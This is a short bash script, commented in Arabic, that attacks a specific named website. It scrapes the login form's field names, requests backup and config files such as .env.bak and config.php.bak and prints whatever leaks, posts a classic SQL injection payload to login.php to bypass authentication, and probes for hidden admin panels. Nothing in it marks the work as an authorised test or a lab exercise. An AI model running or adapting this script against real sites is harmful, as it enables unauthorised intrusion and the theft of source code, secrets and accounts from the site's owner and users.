#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"

echo "=== 1. جلب صفحة تسجيل الدخول (login.php) ==="
curl -s -A "Mozilla/5.0" "$SITE/login.php" -o login.html
echo "حجم الصفحة: $(ls -lh login.html | awk '{print $5}')"
echo "--- حقول الإدخال (أسماء المستخدمين والباسورد) ---"
grep -oE '<input[^>]+>' login.html | grep -oE 'name="[^"]+"' | sort -u
echo -e "\n"

echo "=== 2. البحث عن ملفات نسخ احتياطية (تسريب الكود المصدري) ==="
for file in "login.php.bak" "login.php~" "login.php.save" "config.php.bak" "config.php~" ".env.bak" "db.php.bak" "index.php.bak" "login.txt"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" -A "Mozilla/5.0" "$SITE/$file")
    if [ "$STATUS" == "200" ]; then
        echo "[!] ملف مكشوف: /$file"
        echo "--- محتواه ---"
        curl -s -A "Mozilla/5.0" "$SITE/$file" | head -c 300
        echo -e "\n"
    fi
done

echo "=== 3. اختبار ثغرة SQL Injection في login.php ==="
# نجرب نضرب الفورم بـ Payload كلاسيكي
RESP=$(curl -s -A "Mozilla/5.0" -X POST "$SITE/login.php" -d "username=admin' OR '1'='1&password=admin' OR '1'='1")
echo "$RESP" | grep -iE 'sql|syntax|error|warning|welcome|dashboard' | head -5
echo -e "\n"

echo "=== 4. فحص لوحات تحكم مخفية ==="
for path in "dashboard.php" "admin.php" "users.php" "settings.php" "upload.php" "control.php"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" -A "Mozilla/5.0" "$SITE/$path")
    if [ "$STATUS" == "200" ]; then
        echo "[!] مسار مفتوح: /$path"
    fi
done
